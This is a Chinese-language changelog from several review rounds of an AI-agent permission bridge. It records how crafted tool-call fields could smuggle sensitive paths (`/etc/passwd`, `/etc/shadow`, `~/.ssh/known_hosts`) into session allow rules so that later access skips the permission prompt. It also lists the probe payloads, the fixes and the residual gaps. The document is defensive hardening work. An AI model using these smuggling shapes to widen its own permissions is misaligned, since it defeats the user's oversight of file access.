  ⑥ `bash -C rm -rf` 分歧**只记录、不改行为**；⑦ 「已知不覆盖」清单与终审实测逐条对齐
  （13 条放行那批保持不变，新增的每一条都在测试里对应一条断言）。

### 复审修复（第五轮）：`descendPathValue` 数组分支漏 `atTop` 约束（**阻断**）+ 块级 `path` 过宽（Major）

第五轮独立只读终审对第四轮冻结包给出「上一轮的 8 条泄漏形状全部真关掉（端到端 LEAK 0/8）、
`env -S` 9/9 命中 5/5 不误报、Major 2/3/4 与不变式全部独立复现、读数与冻结全对、变异 4/4 吻合」，
同时在**同一族**又抓到 **1 阻断 + 1 Major + 1 Minor（同根因）**。本节记录本轮改动
（**版本仍 0.7.9**，未发布、未部署）。

- **🔴 阻断（fail-open）：`descendPathValue` 数组分支漏 `atTop` 约束 ⇒ 正文对象伪造块即可偷渡。**
  终审探针改前实测（本仓复现一致）：
  ```
  ok     | ③原始（无 type）—— 第四轮已修              => ["/p/a.json"]
  LEAK   | ③+type:"diff" —— 只加一个键               => ["/p/a.json","/etc/passwd"]
  LEAK   | ③+type:"text"                            => ["/p/a.json","/etc/passwd"]
  LEAK   | 同族：paths[].content / dest[].content / directory[].content / locations[].content + type
  ```
  会因 `item.content` 下钻而泄漏的键共 **23 个**（`path`/`paths`/`file`/`files`/`file_path`/
  `filepath`/`notebook_path`/`absolute_path`/`target_file`/`target_path`/`target`/`dir`/`dirs`/
  `dir_path`/`directory`/`directories`/`dest`/`destination`/`src`/`source`/`uri`/`location`/
  `locations`），改前命中 **22 个**（本仓探针 46 形状：leak 44 / ok 2）。
  **端到端**（真实 `appendUserRule`/`readUserAllowlist` 落临时目录）：
  `{kind:'write', rawInput:{file_path:'/p/a.json', files:[{content:{type:'diff', path:'~/.ssh/known_hosts'}}]}}`
  ⇒ `extractPaths` 含 `~/.ssh/known_hosts` ⇒ 一次 `allow-session` 后会话规则含
  `/Users/arming/.ssh` ⇒ 第二条读 `~/.ssh/known_hosts` 的请求 **`pending` 不增加**
  （`pending=1`，第二次被静默放行），日志 `命中会话期授权（主代理会话 parent-1…，1 路径（目录子树）），自动放行`。
  **根因**：`lib/bridges/acp.js:301-302`（改前行号）
  ```js
  const innerBlocks = contentBlockItems(readOwn(item, 'content'))
  if (innerBlocks) for (const b of innerBlocks) walk(b, depth + 1)
  ```
  这一支**没有 `atTop` 约束**；而 `isContentBlock` 只看 `type` 是否在白名单内 —— **`type` 只是
  正文对象里的一个键，正文完全可控** ⇒ 白名单对「帧字段」是有效判别器，对「正文」不是。
  第四轮的修法②（只认顶层 `content`/`locations`）**只加在 `walk` 的键分支、没加在本分支**
  ⇒ 半应用。文件头声明（`:206-208`）也因此与实现不符：`rawInput.files[].content` 同样是
  「`rawInput` 下的同名键」，却照常下钻取值。
  **修法（1 条删除 + 文档 1 处 + 断言 1 处更正）**：
  ① **删掉该 `item.content` 下钻**（`lib/bridges/acp.js`）—— `content[]` 块内的路径已由
     `walk` 的顶层 `k === 'content'` 分支收集，删掉**不损失任何真帧**；
  ② 文件头声明改为准确表述：只有顶层 `content[]`/`locations[]` 的块内路径会被收集；
     `rawInput.*`/`arguments.*` 下的一切同名键（含 `files[].content`、`paths[].content`、
     `dest[].content` 等**任何** PATH_KEYS 数组元素的 `content`）都是**工具参数正文**，一律当数据剪掉；
  ③ `test/extract-paths.test.js:410-411`（改前行号）的期望 `[TARGET,'/proj/real.ts']`
     **更正**为 `[TARGET]`（理由见下「被更正的既有断言」）。
  验收：23 键 × 2 形状（`{content:{…}}` / `{content:[{…}]}`）= **46/46 恰为 `[TARGET]`、LEAK 0**；
  `locations:[{path:'/p/a.txt', content:{type:'diff',path:L}}]` ⇒ `['/p/a.txt']`；
  端到端会话档/落盘档均无任何 `.ssh`，随后 `~/.ssh/known_hosts` 请求 **`pending` 必须增加**；
  真帧（真①–⑤、多块 Edit、顶层 `content:[{type:'diff',path:'/proj/real.ts'}]`）零回归。
  转红验证：把该下钻加回去 ⇒ 新增用例转红（见下「转红验证」）。
- **🟠 Major-1（fail-open）：块类型白名单对 `path` 键过度接受。**
  终审探针 B5：`content:[{type:'TEXT', path:'/etc/passwd'}]` ⇒ `["/etc/passwd"]`（`type:'diff'`
  才是正常形状）。ACP 里只有**帧级**块类型带 `path`（`diff` 是规范里唯一有 `path` 的
  `ToolCallContent` 变体），`text`/`image`/`audio`/`resource_link`/`resource`/`terminal`
  各带自己的字段（`text`/`uri`/`mimeType`/`terminalId`），没有 `path`。
  **修法**：新增 `FRAME_PATH_BLOCK_TYPES = new Set(['diff','content'])`，`takeFromItem` 与
  `walk` 的泛化 `k === 'path'` 分支**共用**同一个闸 `blockPathAllowed`（两个入口一个判据，
  避免"闸装在一处、绕道在另一处"）。**`content` 在豁免名单里是本轮刻意保留的边界**：
  `content` 块在本仓既有形状恒为 `{type:'content', content:{text:…}}` 的**正文载体**，把它
  一并收掉会让 `test/extract-paths.test.js:317-319`（第三轮 Major-1 的既有断言，本轮
  **未获准改动**）转红；且阻断的 22 个 LEAK 形状全部经由 `rawInput.<PATH_KEYS>[].content`
  下钻（已删除），与该闸无关。若后续终审判定 `content` 也必须收，改
  `FRAME_PATH_BLOCK_TYPES` 一行即可（届时需同步更正 `:319` 的期望并报备）。
  验收：`type:'text'`/`'TEXT'`/`'Text'`/`image`/`audio`/`resource_link`/`resource`/`terminal`
  + `path` ⇒ **不产出**该路径；`type:'diff'`/`'DIFF'` + `path` ⇒ 照旧产出；`text` 块的 `uri`
  是它的真字段 ⇒ 照旧产出。转红验证：把该闸去掉 ⇒ 新增用例转红。
- **🟠 Minor-4（X1，与阻断同根因）：顶层块 `path` 为数组、内嵌带 `type` 的 `content` 块偷渡。**
  `{content:[{type:'diff', path:[L, {content:{type:'diff', path:'/etc/shadow'}}]}]}` 改前 ⇒
  `["/etc/passwd","/etc/shadow"]`。随阻断一并关掉（数组元素的 `content` 不再下钻）：
  现在 ⇒ `["/etc/passwd"]` —— **元素自身的 `path` 是帧字段（取）**，内嵌 `content` 块不是（不取）。

#### 被更正的既有断言（本轮唯一一条，逐条报备）

| 位置 | 改前 | 改后 | 理由 |
| --- | --- | --- | --- |
| `test/extract-paths.test.js:410-411` | `const realBlock = { kind:'edit', rawInput:{ file_path:TARGET, files:[{ content:[{ type:'diff', path:'/proj/real.ts' }] }] } }`<br>`assert.deepEqual(extractPaths(realBlock), [TARGET,'/proj/real.ts'], '真块（ACP 名单内的 type）仍要取块内路径')` | 期望改为 `[TARGET]`，断言串改为「`rawInput.files[].content` 是工具参数正文 ⇒ 即便内层带 ACP 名单内的 type 也不下钻」；**反向断言挪到真·顶层**：`{kind:'edit', rawInput:{file_path:TARGET}, content:[{type:'diff', path:'/proj/real.ts'}]}` ⇒ `[TARGET,'/proj/real.ts']` | 原断言在为**一个不存在的 ACP 形状**背书：ACP 规范里工具调用内容在**顶层** `content[]`，`rawInput.files[].content` 只是**工具参数正文**（被编辑文件里写着一段看起来像块的内容，并不会让它变成块）。`type` 只是正文对象里的一个键、正文完全可控 ⇒ 这条断言把偷渡口钉成了不变式。**未被放宽**：反向断言仍在，只是挪到了真帧形状上。 |

`test/extract-paths.test.js:317-319`（`type:'content'` + `path`）**刻意保持原样未改**——见上方
Major-1 的 `content` 豁免说明。

> **⚠️ 第六轮裁定（后续更新，历史记录保留不改）**：上面这条"刻意保持原样未改"**已被推翻**。
> 裁定认为该断言在为**另一个不存在的 ACP 形状**背书、并且正好充当了偷渡通道的挡箭牌
> （正是为了保住它才把 `FRAME_PATH_BLOCK_TYPES` 放宽成 `['diff','content']`）。第六轮已把
> 块级 `path` 收窄到**只认 `diff`**，并**更正**该断言的期望为 `[]`。详见下方
> 「复审修复（第六轮）」。

#### 本轮只登记、不改（确认已知晓）

- **Minor-1**：`PERMISSION_SCOPE_SLUGS` 只有 `externaldirectory`/`doomloop` 两条，注释已诚实
  声明 `filesystem_write`/`network_access` 之类不会被拦 ⇒ 文档与实现一致，**不动**、也不在任何
  地方写成「已彻底解决」。
- **Minor-2**：**冻结包不含 `node_modules`** —— 直接解包跑 `node --test` 会得到 195/16（缺依赖），
  软链仓库 `node_modules` 后 484/484。冒烟时必须复用仓库 `node_modules`。
- **Minor-3**：`bash deploy.sh` 是本仓与宿主 5 处分歧里**最日常**的一条（本仓放行、宿主
  `shell-stdin` 转交互）⇒ 保持现状，但它是**最可能咬人**的一条（见下方「已知限制」）。
- **Major 1 的已知残余（本轮记录，未修；第七轮收口时更正登记口径）**：`pathKeyAllowed` 只闸
  `path` 这**一个**键名（`(node, key) => (key === 'path' ? blockPathAllowed(node) : true)`）
  ⇒ **除 `path` 以外的全部 `PATH_KEYS`** 在**块对象**上都照收，**不止** `file`/`uri`/`filePath`/
  `file_path` 这四个别名。逐条实测（`{kind:'edit', content:[{type:'text', <key>: L}]}`）：
  `file`/`uri`/`filePath`/`file_path`/`dest`/`src`/`target`/`dir`/`directory`/`notebook_path`、
  `files:[L]`/`paths:[L]`，以及 `{type:'text', dest:{path:L}}` ⇒ **全部产出 `L`**；只有 `path` 不产出
  （块类型白名单 `FRAME_PATH_BLOCK_TYPES` 只对 `path` 生效，对其余键名一律无效）。
  **威胁模型（终审已确认，可接受）**：该形状只在 **toolCall 顶层 `content[]` 的块对象**上成立，
  **不可由被编辑正文控制**（正文里的同名键/块对象要么被整棵剪掉、要么过不了"只认顶层 + 形状合格"
  的块资格）⇒ **不是新阻断**，下一轮复审不要把 `dest`/`target` 当新发现重报。本轮只做终审点名的
  口径（`path`），不擅自扩大面；若要一并收紧，需先确认没有真实载荷依赖"非 diff 块 + 这些路径
  字段"，并配用例与重新冻结。

### 复审修复（第六轮）：块级 `path` 收窄到**只认 `diff`** + **信封边界**（`rawInput`/`arguments` 下数组一律不取路径）

第六轮裁决把两条"方向 fail-closed"的口径钉死。两条都不是"再补一个键名"，而是**收窄边界** ——
前五轮反复复漏的根因是：只要"**正文**里嵌了路径键"还能决定授权，补名单就永远补不完
（`path`/`file`/`uri`/`filePath`/`file_path`/`dest`/`src`/`target`… 下一个键名又会漏一次），
而正文是**被编辑/被写入的内容**，仓库里任何文件都可以写着 `/etc/passwd`、`~/.ssh`。

#### ① 块级 `path` 的闸收窄到 strict：`FRAME_PATH_BLOCK_TYPES = new Set(['diff'])`

- 改前：`new Set(['diff', 'content'])`。豁免 `content` 的**唯一**理由是"要保住
  `test/extract-paths.test.js:317-319` 那条既有断言" —— 该断言要求实现必须收下
  `{type:'content', path:'/p/a.json'}` 块身上的 `path`。**断言与实现互相为对方的不收紧背书**，
  这正是"五轮都关不干净"的机制之一。
- 改后：`new Set(['diff'])`。ACP 里只有 `ToolCallContent::Diff` 带 `path`；
  `text`/`image`/`audio`/`resource_link`/`resource`/`content`/`terminal` 各带自己的字段
  （`text`/`data`/`uri`/`content`/`terminalId`），**没有 `path`**。
  该断言在为**一个不存在的 ACP 形状**背书 ⇒ 本轮一并更正（见下表）。
- 验收（逐条真跑）：`type:'text'/'TEXT'/'Text'/'image'/'IMAGE'/'audio'/'resource_link'/
  'resource'/'terminal'/'content'/'CONTENT'` + `path` ⇒ **不产出**；
  `type:'diff'/'DIFF'` + `path` ⇒ **照旧产出**（大小写不敏感）；
  `text` 块的**真字段** `uri` 照旧产出、其 `path` 不产出。

#### ② 信封边界：`rawInput` / `arguments` 下的数组/对象一律不取路径、也不下钻

- **为什么不是加键名**：第五轮修完"数组元素的 `content` 不再下钻"之后仍留着一族 ——
  信封下的**数组元素**照样按 `PATH_KEYS` 取值，`files:[{path:L}]`、`files:[{file:L}]`、
  `files:[{file_path:L}]`、`files:[{uri:L}]`、`files:[{dest:L}]`、`files:[{type:'text',file:L}]`
  全部把**工具参数正文**里的路径送进产物。同一族已经吃了五轮 ⇒ 本轮按**边界**关，不按键名关。
- **新口径（三条一起才是关的）**：
  1. **只有 toolCall 顶层**的 `content[]` / `locations[]` 允许从**块内**取路径
     （块类型按白名单，且 `path` 只对 `diff` 成立）；
  2. **`rawInput` / `arguments` 下的数组/对象（任何键名、任何深度）一律不取路径、也不下钻**
     —— 它们是**工具参数正文**；块内再嵌 `content` 同样不下钻；
  3. 但信封**顶层自己**的**标量**路径字段**照旧取** —— `rawInput.file_path` 是 qoder Edit 帧的
     命脉，claude/codex 的 `arguments.file_path`、以及 `arguments` 为 JSON 字符串的信封形态
     也必须照旧工作。**这是真实帧的命脉，不许弄丢。**
- 实现落点：`walk` 新增 `inEnv` 形参（信封内为 `true`）；数组分支 `if (inEnv) return`；
  `PATH_KEYS` 分支 `if (inEnv && typeof v !== 'string') continue`。
- **⚠️ 本轮实测过的回归（已修，留作哨兵）**：进信封时若把 `atTop` **原样透传**
  （`walk(v, depth + 1, k, atTop, true)`），信封内的 `content`/`locations` 会被
  `k === 'content' || k === 'locations'` 那一支当**顶层块数组**收下 ——
  `rawInput.content:[{type:'diff',path:L}]` / `rawInput.locations:[{path:L}]` 立刻复漏，
  等于把刚关上的口子从"信封"这一侧重新打开。正确写法是 `walk(v, depth + 1, k, false, true)`
  （进信封即不再是 toolCall 顶层）。

- **边界 B（登记，未关闭 · 嵌套信封的标量仍会被取）**：信封内**再嵌** `rawInput`/`arguments`
  （即**嵌套信封**）时，其**标量**路径字段仍会被取；同一层信封内的数组/对象则一律剪掉（⇒ 不产出）。
  终审与本轮各自实测的四例：`{rawInput:{rawInput:{file_path:L}}}`、
  `{rawInput:{arguments:{file_path:L}}}`、`{arguments:{rawInput:{file_path:L}}}`、
  `{rawInput:{arguments:'{"file_path":"L"}'}}` ⇒ **仍产出该路径**；
  而 `{rawInput:{rawInput:{files:[{path:L}]}}}`、`{rawInput:{rawInput:{edits:{path:L}}}}` ⇒ `[]`。
  机制：`STRUCTURAL_KEYS` 分支无条件 `walk(v, depth + 1, k, false, true)` 继续下钻，只有
  "信封内的**非标量**"才被剪掉 ⇒ 嵌套层级的**标量**照旧取值。本仓全量语料中**无确证真帧**依赖
  该形状（真帧命脉是**单层**信封顶层的标量）。**不关闭**：终审建议先拿到实机 ACP 帧再动；若要关闭，
  把 `lib/bridges/acp.js` 的 `STRUCTURAL_KEYS` 分支在 `inEnv === true` 时改为 `continue` 即可
  （一行，需配用例与重新冻结）。

#### 被更正的既有断言（本轮 2 条，逐条报备）

| 位置 | 改前 | 改后 | 理由 |
| --- | --- | --- | --- |
| `test/extract-paths.test.js:317-319`（更正后落在 `:332`–`:349`，断言在 `:349`） | `const frame = { kind:'edit', content:[{ type:'content', path:TARGET, content:{ text:{ path:'/etc/passwd' } } }] }`<br>`assert.deepEqual(extractPaths(frame), [TARGET])` | 期望改为 `[]`（连 `TARGET` 也不取），并补一条**反向**断言：同一形状换成 `type:'diff'` ⇒ `[TARGET]` | 两条理由缺一不可：① **块级 `path` 只对 `diff` 成立**，ACP 的 `content` 变体没有 `path` 字段，帧里那个 `path` 是**正文对象里的一个键**——该断言在为**不存在的 ACP 形状**背书，且与第五轮 B5 探针（`content:[{type:'TEXT',path:'/etc/passwd'}]`）同族；② 它同时是**偷渡通道的挡箭牌**（第五轮正是为保住它才放宽 `FRAME_PATH_BLOCK_TYPES`）。**未被放宽**：`diff` 块的正向断言在本行就地补上。 |
| `test/extract-paths.test.js:65-70`（更正后落在 `:69`–`:82`，断言在 `:81-82`） | `assert.deepEqual(extractPaths({ rawInput: { paths: ['/proj/1.txt', '/proj/2.txt'] } }), ['/proj/1.txt', '/proj/2.txt'])` | 期望改为 `[]`，并就地写明理由与代价 | `rawInput.paths` 是**工具参数正文里的数组**，不是 toolCall 顶层的块数组——正文由被编辑内容决定，`paths:[…]` 里完全可以写着 `/etc/passwd`、`~/.ssh`。只要"信封内数组按 `PATH_KEYS` 取值"还在，补键名就补不完。**代价（明确记录、方向 fail-closed）**：真出现"产品把路径以数组形式放在 `rawInput` 下"的形状会少预填一条 ⇒ 弹框预填为空、用户手填。本仓全量语料（`lib`/`roles`/`docs`）中**没有任何**产品以此形状下发路径的确证证据；确证真帧走的是信封**顶层标量**，那一路有专门用例守着。 |

#### Tests（第六轮）

- 新增 `test/extract-paths.test.js` describe **「v0.7.9 第六轮裁定：信封边界（rawInput/arguments
  下数组一律不取路径）」**（6 条）：23 个 `PATH_KEYS` × 9 种形状 × 2 种信封（`rawInput`/`arguments`）
  = **23 × 9 × 2 = 414 次迭代 / 828 条断言**（每轮迭代 2 条 `deepEqual`；含跑满计数断言，
  防"循环提前退出"式假绿）；信封下**对象**与**深度嵌套**同族；
  信封内 `content`/`locations` **不是**块数组（`atTop` 回归哨兵）；`locations[].content` 不下钻；
  块级 `path` 只认 `diff` 的阳性/阴性矩阵；**真帧零损失**（真①–⑤、多块 `content[]`、
  `locations[]` 三写法 + 纯字符串、`arguments` JSON 字符串信封、信封顶层标量 + 信封内数组并存）。
- 新增 `test/permission-handler-wiring.test.js` describe **「v0.7.9 第六轮裁定：信封内数组不得把
  正文路径写进会话/落盘规则」**（4 条）：前置（信封内数组/对象零贡献 + strict `diff`）；
  **端到端会话档**（`allow-session` 后会话规则无任何 `.ssh`，随后 `~/.ssh/known_hosts`
  的 `pending` **必须增加**）；**端到端落盘档**（真实 `appendUserRule`/`readUserAllowlist`
  写**临时目录**，绝不碰真实 `~/.dsh`；读回的落盘规则无 `.ssh`，且 `~/.ssh/known_hosts`
  仍弹窗）；**对照（差分）**——证明断言不是恒真的空断言。
- `node --test test/*.test.js` ⇒ **`# tests 504 / # suites 73 / # pass 504 / # fail 0 /
  # cancelled 0 / # skipped 0 / # todo 0`**，退出码 `0`（第五轮冻结读数 494 ⇒ 本轮 **+10**）。
- `node scripts/lint.js` ⇒ `lint ok: 56 files`，退出码 `0`。`node --check` 对
  `lib/bridges/acp.js` 与两个测试文件均通过。
- **转红验证 2 项（各贴原始输出 + 逐字节恢复自证）**：
  1. 去掉 `walk` 的 `if (inEnv && typeof v !== 'string') continue` ⇒ **7 条转红**，原始读数
     `rawInput.path = [{path}]` 用例 actual `['/p/a.json','/etc/passwd']`（期望 `['/p/a.json']`）、
     端到端会话档 `suggestedDirs` actual 多出 `/Users/arming/.ssh`。恢复后 `cmp` 逐字节一致、
     md5 回基线 `1058cf85d762b2523f6a03206eb37292`、`MUT-` grep 计数 `0`、复跑 504/504/0。
  2. `FRAME_PATH_BLOCK_TYPES` 改回 `['diff','content']` ⇒ **4 条转红**（含被更正的 `:317-319`
     与两条新文案），原始读数 `+ actual ['/p/a.json'] / - expected []`。恢复自证同上。

#### 冻结包成员数（说明，非缺陷）

冻结包 `/tmp/dsh-plugin-product-subagents-0.7.9-freeze.tar.gz` **排除仓库内历史 `.tgz` 产物**
（`--exclude='*.tgz'`）⇒ 成员数 **88**（不必凑回 92）。上一轮冻结包同为 88 成员 / 319706 B，
成员数口径一致、可比。

### 缺口A：授权决议可携带 `paths`（用户给定目录），且 `paths` 与 `tools` 互斥

用户需求：授权球只有「按自动分析出的路径记」这一种粒度，想把授权收紧到**自己指定的
那几个目录**（或者干脆一个目录都不给、只按工具记）。

- **决议载荷新增可选字段** `paths: string[]`
  （`product-subagents/permission-decision`，`lib/index.js:142-146`）。它挂在不影响既有
  决议形状的旁挂表上（`decisionPaths` / `decisionPathsKey` / `takeDecisionPaths`，
  `lib/index.js:93-101`）：**不改** `pendingDecisions.settle` 的入参与
  `{childId, permId, answer}` 的既有断言形态；按 `${childId}\0${permId}` 建键，
  取用即删（`Map` 不留残渣），permId 未命中的决议不登记。
- **三种语义，互斥且只有这三种**（单点判定点 `lib/index.js:474-486`，纯函数
  `planGrantWrites`，`lib/permission-rules.js:355`）：

  | 客户端给的 `paths` | 出口 | 路径档 | 工具名档 |
  | --- | --- | --- | --- |
  | 没给（非数组/缺字段 = 老客户端） | `legacy` | 照旧写自动分析结果 | 照旧写 |
  | 给了，最终目录集**非空** | `paths` | 只写用户给定那组目录 | **不写** |
  | 给了，为 `[]` **或全部被服务端判非法** | `tools` | **一条不写** | 只写 `product:toolName` |

  互斥由两个布尔量单点投影：`writePathTier = plan.mode !== 'tools'`、
  `writeToolTier = plan.mode !== 'paths'`（`:485-486`），`allow-session` 与
  `allow-always` 两条分支都只看它，不再各自判一遍，避免同一份语义给出两个答案。
- **不可盲信客户端**：给定目录在服务端重新校验
  （`validateDeclaredPaths`，`lib/permission-rules.js:294`）——只认「非空字符串 +
  绝对路径」，做**词法**规范化（剥引号/尾部标点、展开 `~`、解析 `.`/`..`、去尾部分隔符），
  逐条丢弃 **空串 / 纯空白 / 相对路径 / 文件系统根（`/`、`//`、`" / "`）/ 含 NUL /
  含换行 / 非字符串**并记录原因；**全被丢弃 ⇒ 与 `[]` 同义**（走工具档）。
  不做 realpath：客户端声明的是「目录意图」而不是磁盘真相，跟着软链走反而会把授权挪到链外。
- **安全护栏（本轮实现中发现并关掉的一个洞）**：用户给定的目录**绕开**
  `expandPathsWithParents`（`sessionRules.add(..., {expand: plan.expand})`，
  `plan.expand === false`；`lib/permission-state.js:207-216`）。自动分析给的是**文件**
  路径，取父目录是为了「兄弟文件不再弹窗」；客户端给的已经是目录，再升一级会把
  「放行 `/tmp/newproj`」放大成「放行 `/tmp`」——而新建工程目录**大多还不存在**，
  不存在的目录 `statSync` 失败会被当成文件，放大得更狠。
  用例：「安全护栏：声明一个尚不存在的目录 ⇒ 不得被展开成它的父目录」。
- **落盘侧**（`lib/index.js:565-582`）：`allow-always` 同样按 `plan` 分支——
  `paths` 档落用户给定目录（note 写明「目录由用户给定」）、`legacy` 档与改动前逐字节
  一致（不带 note）、`tools` 档落 `tools: ["<product>:<toolName>"]`。
  ⚠️ **`tools` 档落盘是新增能力**：`lib/user-allowlist.js` 的模块头原话是「按钮
  『总是允许』只持久 `paths`，从不写 `tools`」。本版把它扩成「`paths: []` 时落工具档」，
  影响面比一条路径授权**更宽**（同项目同工具的任意路径此后一律免弹，跨会话存活）。
  它只在用户**显式清空目录并点击总是允许**时发生，且仍受 `rule.cwd` 全等与产品前缀约束；
  这是本轮唯一的、刻意的落盘面放宽，已用
  「allow-always + paths: [] ⇒ 落盘为工具档 `tools:["qoder:bash"]`（新增落盘维度，须如实上报）」
  钉住，读回与命中（含跨 cwd、跨产品两个反例）都在用例里。
- **日志**（`lib/index.js:487-498`）：`allow-session` / `allow-always` 各打一行
  「授权写入判定点 → 档位=… 来源=… 规则=…（原样打印最终写入的规则集）…；服务端丢弃
  非法条目 N 条：原因(值) …」，三档文案互不相同，归因不混。
- **不做**：`tools` 与 `paths` 同时写（用户明示铁律）；客户端 `paths` 里出现根目录
  （`= 该会话内任意路径免弹`）；把 `legacy` 出口也过一遍校验（那会改变老客户端行为）。

### 缺口B：`permission-pending` 载荷新增 `suggestedDirs`（本版又补了 `inferredDirs`，见缺口D 修正）

- 新增字段 `suggestedDirs: string[]`（调用点 `lib/index.js:421` + 载荷字段 `:434`，纯函数
  `suggestedDirs`，`lib/permission-rules.js:386`）：对本次请求的**结构化**路径做
  「已存在的目录保留自身 / 文件取父目录 / 去重 / 词法规范化 / 丢根目录」，供 dispatch
  授权弹框那个「每行一个路径」的**可编辑文本框**预填，排在 `inferredDirs` 之前
  （弹框形态与来源收窄见缺口D 修正一节）。
- **既有 `paths` 字段语义一字未改**（仍是本次请求的结构化路径原文），新增是纯加法，
  老消费方不受影响；判定顺序、类别、工具名等其余键全部保留。
- `suggestedDirs` 的输出**不是**授权依据：真正写规则时用的仍是 `planGrantWrites` 的
  结果，二者刻意分离（预填给用户看的目录和被写入的目录可以不同）。

### 缺口C：`requestPermission` 日志改为结构化摘要

- `lib/bridges/acp.js` 的 `makeClient.requestPermission` 里那句
  `JSON.stringify(params.toolCall)?.slice(0, 500)` 换成
  `logRequestPermissionToolCall(command, params)`（调用点 `:789`；新函数
  `summarizeToolCallForLog` `:265`、`logRequestPermissionToolCall` `:347`）。
- **无条件**打印，每个字段**各自限长**、互不挤占：`toolCallId` / `kind` /
  `name` / `title` / `_meta` 的命名空间键名与其中的 `toolName`（qoder 的真名只在这里）/
  每个 diff 块的 `path`（无 diff path 时按 `rawInput.file_path` → `path` → `filePath`
  回退）与 `pathCount` / `locations[]` / `rawInput` 的**键名**（值一律截断）/
  `arguments` / `bodyChars`（正文真实长度）/ `preview`（正文预览，默认 **200** 字符，
  超出标 `…[+N字符]`）。载荷不是对象时如实打 `type=…`，不抛。
- 旧写法为什么必须换掉（差分实测，见 `test/toolcall-log-summary.test.js`）：Edit/Write
  帧的正文动辄 9KB，排在正文**之后**的字段整段被截没——包括 `_meta`（于是日志里根本
  看不到真工具名）、以及当正文块排在 diff 块之前时的 `content[].path` 与 `toolCallId`。
  排在正文之前的 `toolCallId`/`kind`/`rawInput.file_path` 旧写法本来也打得出，
  用例对此**如实承认**，不把差分写成「旧日志全瞎」。
- 前缀形状不变（`[product-subagents:perm] <command> requestPermission …`，仍走
  `console.warn`/stderr），既有 grep 抓法继续有效；诊断失败静默吞掉，绝不反过来搞崩审批链路。

### 缺口D：路径提取（规则面）移除对 diff 正文的文本扫描

- `extractPaths`（`lib/bridges/acp.js:51`）改为**结构化优先、兜底收口**：
  - Edit/Write/delete/move 等帧**只**认结构化字段：`content[].path` →
    `rawInput.file_path`/`rawInput.path` → `locations[].path`；
    **绝不**扫 `newText`/`oldText`/`content[].text` 等 diff 正文。
  - 兜底只允许一种场合：执行类帧（`kind` ∈ `execute`/`exec`/`shell`/`bash`/`command`；
    `kind` 缺失时看 `name`/`title` 的 slug）且结构化一无所获时，扫**命令正文**
    （`scanExecuteCommandPaths`，`:106`）——命令正文里的路径**就是**本次请求的客体
    （`cat /etc/hosts` 的对象确实是 `/etc/hosts`）。`kind` 明确为非执行类时一票否决，
    即便帧里夹带 `command` 字段也不扫。
  - 其它帧结构化一无所获 ⇒ 返回空集（宁可少一条路径去弹窗，也不写一条假授权）。
- 为什么必须收：会话级授权写的是「每条路径的上一级目录」，0.7.8 的兜底把 diff 正文里
  出现的字符串（`/etc/passwd`、`~/.qoder/settings.json`、示例路径、被测试的 fixture 路径…）
  也当请求路径 ⇒ **一条假路径就足以把一个无关目录写进授权集**。这不是显示瑕疵，是正确性前提。
- `scanPathsLoose` **不删**（本版修订口径），但它的产物**只有一条出路**：作为
  `permission-pending` 的 `inferredDirs`，预填进弹框文本框里 `suggestedDirs` **之后**
  的那几行。头注释（`lib/bridges/acp.js:190-206`）已改成这个契约：它的值**不得**进
  `extractPaths`、**不得**并进 `suggestedDirs`、**不得**出现在任何**自动**规则写入实参上；
  `extractPaths` 的函数体里也不许再出现它（`test/permission-handler-wiring.test.js` 的
  「源码不变量」用例同时钉这三条）。`test/extract-paths.test.js` 的差分用例继续拿它当"旧实现会怎样"
  的对照。
- ⚠️ **与本条转述不同的一处，如实上报**：用户口径是「只扫 `rawInput.command`」。
  实现同时接受老模型载荷的 `arguments.command`（含 `arguments` 是 JSON 字符串的形态），
  否则仓库既有的 `test/allowlist.test.js`「extractPaths: 嵌套 arguments 与 content 文本」
  这条历史用例会退化。收窄回「只认 `rawInput.command`」需要用户裁决（会把一类真实载荷
  的路径识别能力关掉）。两种来源都不碰 diff 正文，「绝不扫正文」这条保证未打折。
- `locations` 的裁决：**保留**，并已在 `extractPaths` 头注释与
  `PATH_KEYS` 处标注为「来源之一，不得作为唯一来源，更不得因为要喂 `locations` 而
  恢复正文扫描」。理由：ACP 规范里 `locations` 就是「本次调用触碰的文件位置」，
  语义正确（opencode 系实测会填）；qoder 目前不填它，保留无害。

### 缺口D 修正（用户改判两轮）：正文推测出的目录只作为 `inferredDirs` 预填，绝不进自动规则

上一节把正文扫描彻底挡在规则之外之后，用户改判：**方向对，但正文扫描正好可以喂弹框
预填**——只要加一道闸门。闸门的形式是**两个字段**（来源不同、预填顺序不同），而不是
一个字段。第二轮把**弹框形态定稿**：**没有勾选框**，弹框就是一个「每行一个路径」的
**可编辑文本框**，预填 = `suggestedDirs` 后接 `inferredDirs`（两档已互斥去重，直接顺序
拼接即可），用户**手动改行、手动删行**——删掉一行就等于去掉该项，也可以把某行改成
**更上层**的目录。

- **两个字段为什么仍然分开**（既然 UI 只是把它们拼成一段文本）：① 日志要能归因某一行
  是「实际触达」还是「正文推测」；② 「`paths` 缺省时的**自动**分析只用结构化结果」这条
  规则需要一条可断言的字段边界。分开**不是**两种勾选状态。
- **为什么要挡住正文推测项**：正文是被编辑的**内容**，不是意图——仓库里随便一个文件
  就可以写着 `/etc/passwd`、`~/.ssh/id_rsa`、`~/.qoder/settings.json`。若把它们和实际
  触达项混进同一档，用户无从判断哪些行值得删，而 `paths` 缺省时的自动分析会直接把
  这些敏感目录写成规则。
- **`suggestedDirs`（预填在前）的来源被收窄成"结构化"**：`content[].path`（diff 块）、
  `rawInput.file_path`/`rawInput.path`、`locations[].path`，以及 `kind==='execute'`
  时从 `rawInput.command` 识别出的路径——即 `extractPaths` 的结果，也就是本次请求
  **实际触达**的东西。语义与来源限制写在 `lib/permission-rules.js:369-385` 头注释
  （函数体 `:386`）。
- **`inferredDirs`（预填在后）= `scanPathsLoose` 的产物**，规范化口径与
  `suggestedDirs` 完全一致（同一套 `canonicalPath` + 取父目录 + 去重 + 丢根目录），
  并**排除** `suggestedDirs` 里已有的项。新函数 `inferredDirs` 在
  `lib/permission-rules.js:429`（契约写在 `:399-428`）；调用点唯一，在
  `lib/index.js:426`，字段落在载荷的 `:435`。排除的意义：同一目录若两档都有，
  文本框里就会出现**两行**，用户删一行还留着另一行。
- **不变的安全性质**（`test/permission-handler-wiring.test.js` 缺口D 修正那组钉住）：
  ① 没有任何来自文本扫描的路径会**自动**成为规则——用户改行/删行后，剩下的行经决议
  载荷的 `paths` 通道**显式**回传，仍要过 `validateDeclaredPaths` 服务端校验才可能写入；
  ② `extractPaths` 函数体不含 `scanPathsLoose`（自动规则输入只有结构化那一份）；
